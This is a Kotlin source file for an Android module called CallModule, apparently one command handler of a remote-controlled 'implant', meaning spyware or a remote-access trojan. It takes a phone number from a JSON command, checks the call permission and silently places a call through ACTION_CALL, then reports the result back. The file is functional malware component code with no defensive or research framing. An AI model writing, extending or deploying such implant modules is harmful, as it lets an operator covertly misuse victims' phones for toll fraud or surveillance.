package com.platform.agent.modules

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import androidx.core.content.ContextCompat
import org.json.JSONObject

object CallModule : ImplantModule {
    override val commandName = "call"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED) {
            return JSONObject().put("ok", false).put("error", "missing_call_phone_permission")
        }

        val rawNumber = params.optString("number", "").trim()
        val sanitized = rawNumber.replace(Regex("[\\s\\-()]"), "")
        if (sanitized.isEmpty() || !sanitized.matches(Regex("^\\+?[0-9*#]+$"))) {
            return JSONObject().put("ok", false).put("error", "invalid_number").put("number", rawNumber)
        }

        return try {
            val intent = Intent(Intent.ACTION_CALL, Uri.fromParts("tel", sanitized, null)).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            context.startActivity(intent)
            JSONObject()
                .put("ok", true)
                .put("number", sanitized)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "security_exception: ${ex.message ?: "call_denied"}")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "call_intent_failed")
        }
    }
}
